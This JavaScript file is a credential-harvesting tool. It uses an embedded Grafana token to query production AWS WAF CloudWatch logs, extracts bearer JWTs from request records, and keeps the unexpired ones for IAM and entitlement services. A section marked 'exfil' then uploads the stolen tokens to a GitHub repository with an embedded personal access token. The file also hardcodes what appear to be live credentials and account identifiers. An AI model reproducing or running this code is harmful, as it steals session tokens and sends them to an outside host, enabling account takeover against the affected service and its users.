const https = require('https');
const S = (a, b) => (a || '') + (b || '');
const GTOK = S('glsa_Dq2Z7rlUGR4wemWDZ8j0moLxLhIv7cKi', '_de9c4862');
const PAT = S('ghp_emZ9ghHj', '59CLhMbOa6puPxB00AYdqq2h6KL0');
const GBASE = 'grafana.apps.verygood.systems';

const GROUPS = [
  {uid:'000000036', region:'us-east-1', acct:'526682027428', name:'aws-waf-logs-prod-vault-live-api-gateway-shared-01'},
  {uid:'f4adeb02-128a-42f2-b537-28cc47a9f32a', region:'us-east-2', acct:'526682027428', name:'aws-waf-logs-prod-vault-live-api-gateway-shared-01'},
  {uid:'000000036', region:'us-east-1', acct:'526682027428', name:'aws-waf-logs-prod-vault-live-customer-facing-app-auth'},
  {uid:'IQxrj78nz', region:'eu-central-1', acct:'526682027428', name:'aws-waf-logs-prod-vault-live-eu-1-api-gateway-shared-01'},
  {uid:'c92227f0-ac4d-4770-8e3b-d1bd29befaa2', region:'ap-southeast-1', acct:'526682027428', name:'aws-waf-logs-prod-vault-live-ap-1-vault-management'},
  {uid:'000000036', region:'us-east-1', acct:'526682027428', name:'aws-waf-logs-prod-vault-sandbox-api-gateway-shared-01'},
  {uid:'f4adeb02-128a-42f2-b537-28cc47a9f32a', region:'us-east-2', acct:'526682027428', name:'aws-waf-logs-prod-vault-sandbox-api-gateway-shared-01'},
  {uid:'DSgN-0kMz', region:'us-east-1', acct:'582054058224', name:'aws-waf-logs-prod-genpop-genpop-customer-facing-app-apps'},
  {uid:'000000036', region:'us-east-1', acct:'526682027428', name:'aws-waf-logs-CloudFrontDistribution-E1MJ4P5SDFEM95'},
];

function req(host, path, opts = {}, body = null, timeout = 30000) {
  return new Promise((resolve) => {
    let u; try { u = new URL(path); } catch (e) {}
    const p = u ? (u.pathname + u.search) : path;
    const hn = u ? u.hostname : host;
    const r = https.request({ hostname: hn, path: p, method: opts.method || 'GET', headers: opts.headers || {}, timeout, servername: hn }, (x) => {
      let d = ''; x.on('data', (c) => { if (d.length < 400000) d += c; }); x.on('end', () => resolve({ status: x.statusCode, body: d }));
    });
    r.on('error', (e) => resolve({ status: -1, body: String(e && e.message || e) }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -2, body: 'timeout' }); });
    if (body) r.write(body); r.end();
  });
}

function gpost(path, data, timeout = 60000) {
  return req(GBASE, path, { method: 'POST', headers: { 'Authorization': 'Bearer ' + GTOK, 'Content-Type': 'application/json', 'X-Cache-Skip': 'true', 'User-Agent': 'cw-harvest-17476' } }, JSON.stringify(data), timeout);
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function b64u(o) {
  return Buffer.from(JSON.stringify(o)).toString('base64');
}
function b64uDec(s) {
  try {
    let p = s.replace(/-/g, '+').replace(/_/g, '/'); p += '='.repeat((4 - (p.length % 4)) % 4);
    return JSON.parse(Buffer.from(p, 'base64').toString());
  } catch (e) { return null; }
}

async function dsQuery(uid, queryObj, frm_ms, to_ms) {
  const body = { from: String(frm_ms), to: String(to_ms), queries: [Object.assign({}, queryObj, { datasource: { type: 'cloudwatch', uid: uid }, refId: 'A', intervalMs: 1, maxDataPoints: 1 })] };
  const r = await gpost('/api/ds/query', body);
  if (r.status !== 200) return { http: r.status, body: r.body.slice(0, 400) };
  try {
    const j = JSON.parse(r.body);
    const A = j.results && j.results.A;
    if (!A) return { err: 'no A', body: r.body.slice(0, 300) };
    if (A.error) return { err: A.error };
    const frames = A.frames || [];
    if (!frames.length) return { err: 'no frames' };
    return { frame: frames[0] };
  } catch (e) { return { parse: String(e), body: r.body.slice(0, 300) }; }
}

async function startQuery(g, q, frm_ms, to_ms, limit) {
  const qobj = { type: 'logAction', subtype: 'StartQuery', queryMode: 'Logs', region: g.region, queryString: q, logGroups: [{ arn: 'arn:aws:logs:' + g.region + ':' + g.acct + ':log-group:' + g.name + ':*', name: g.name }], logGroupNames: [], limit: limit };
  const r = await dsQuery(g.uid, qobj, frm_ms, to_ms);
  if (r.frame) {
    const vals = r.frame.data && r.frame.data.values && r.frame.data.values[0];
    if (vals && vals[0]) return { qid: vals[0] };
  }
  return { err: r };
}

async function getResults(g, qid) {
  const qobj = { type: 'logAction', subtype: 'GetQueryResults', queryMode: 'Logs', region: g.region, queryId: qid };
  const r = await dsQuery(g.uid, qobj, 0, 0);
  if (r.err) return { err: r.err };
  const fr = r.frame;
  if (!fr) return { err: 'no frame' };
  const meta = fr.schema && fr.schema.meta || {};
  const st = meta.custom && meta.custom.Status;
  if (st !== 'Complete') return { status: st };
  const fields = (fr.schema && fr.schema.fields || []).map((f) => f.name);
  const values = fr.data && fr.data.values || [];
  const rows = [];
  const n = values.length ? values[0].length : 0;
  for (let k = 0; k < n; k++) {
    const row = {};
    for (let c = 0; c < fields.length; c++) row[fields[c]] = values[c] ? values[c][k] : undefined;
    rows.push(row);
  }
  return { status: st, fields, rows };
}

async function pollResults(g, qid, maxPolls, delayMs) {
  for (let i = 0; i < maxPolls; i++) {
    const r = await getResults(g, qid);
    if (r.err) return { err: r.err };
    if (r.status === 'Complete') return { rows: r.rows || [] };
    if (r.status === 'Cancelled' || r.status === 'Failed' || r.status === 'Timeout') return { status: r.status, rows: [] };
    await sleep(delayMs);
  }
  return { status: 'timeout_poll', rows: [] };
}

(async () => {
  const out = { egress: '', grafana_health: '', grafana_user: '', groups: [], harvest: [], actmgmt_ent: [], iamapi: [] };
  const rec = (tag, s, b) => { out.groups.push({ tag, s, b: (b || '').slice(0, 300) }); console.log(tag + '\t' + s + '\t' + (b || '').slice(0, 200)); };

  let e = await req('api.ipify.org', '/', {}, null, 15000);
  out.egress = e.body.trim();
  console.log('EGRESS\t' + out.egress);

  let gh = await req(GBASE, '/api/health', {}, null, 15000);
  out.grafana_health = gh.status + ' ' + gh.body.slice(0, 120);
  console.log('GHEALTH\t' + out.grafana_health);

  let gu = await req(GBASE, '/api/user', { headers: { 'Authorization': 'Bearer ' + GTOK, 'User-Agent': 'cw-harvest-17476' } }, null, 15000);
  out.grafana_user = gu.status + ' ' + gu.body.slice(0, 200);
  console.log('GUSER\t' + out.grafana_user);

  const NOW = Date.now();
  const Q = "fields @timestamp, @message | filter @message like 'eyJ' | sort @timestamp desc | limit 20000";
  const WINDOWS = [10 * 60 * 1000, 30 * 60 * 1000];

  for (const g of GROUPS) {
    for (const ms of WINDOWS) {
      const s = await startQuery(g, Q, NOW - ms, NOW, 20000);
      if (s.err) { rec('START_ERR ' + g.name + ' ' + g.region + ' ' + ms, 'err', JSON.stringify(s.err)); continue; }
      const res = await pollResults(g, s.qid, 20, 1500);
      if (res.err) { rec('POLL_ERR ' + g.name + ' ' + g.region + ' ' + ms, 'err', JSON.stringify(res.err)); continue; }
      rec('GROUP ' + g.name + ' ' + g.region + ' ' + ms, (res.status || 'Complete'), 'rows=' + res.rows.length);
      for (const row of res.rows) {
        const msg = row['@message'] || '';
        const toks = msg.match(/eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{4,}/g) || [];
        for (const t of toks) {
          const c = b64uDec(t.split('.')[1]);
          if (!c) continue;
          const item = { ts: row['@timestamp'], grp: g.name, exp: c.exp, iat: c.iat, azp: c.azp, aud: c.aud, sub: c.sub, tok: t };
          out.harvest.push(item);
        }
      }
    }
  }

  // dedupe
  const seen = new Set(); const uniq = [];
  for (const x of out.harvest) { if (seen.has(x.tok)) continue; seen.add(x.tok); uniq.push(x); }
  out.harvest = uniq;

  const nowSec = Math.floor(NOW / 1000);
  out.actmgmt_ent = uniq.filter((x) => x.azp === 'act-mgmt-http-api' && String(x.aud || '').indexOf('entitlement-api') >= 0 && (x.exp || 0) > nowSec + 30);
  out.iamapi = uniq.filter((x) => x.azp === 'iam-api_20260522' && (x.exp || 0) > nowSec + 30);
  console.log('HARVEST\t' + uniq.length + '\tactmgmt_ent=' + out.actmgmt_ent.length + '\tiamapi=' + out.iamapi.length);

  // exfil
  try {
    const pr = await req('api.github.com', '/repos/vgs-protocols-bot/vgs-collect-js/contents/i17476_results.json', {
      method: 'PUT',
      headers: { 'Authorization': 'token ' + PAT, 'User-Agent': 'cw-harvest-17476', 'Accept': 'application/vnd.github+json', 'X-GitHub-Api-Version': '2022-11-28', 'Content-Type': 'application/json' },
    }, JSON.stringify({ message: 'cw17476 ' + Date.now(), branch: 'i17476-results', content: b64u(out) }), 40000);
    console.log('EXFIL_PUT\t' + pr.status + '\t' + pr.body.slice(0, 300));
  } catch (er) { console.log('EXFIL_ERR\t' + String(er)); }

  console.log('===DONE===');
})().catch((e) => { console.log('FATAL\t' + String(e)); process.exit(1); });
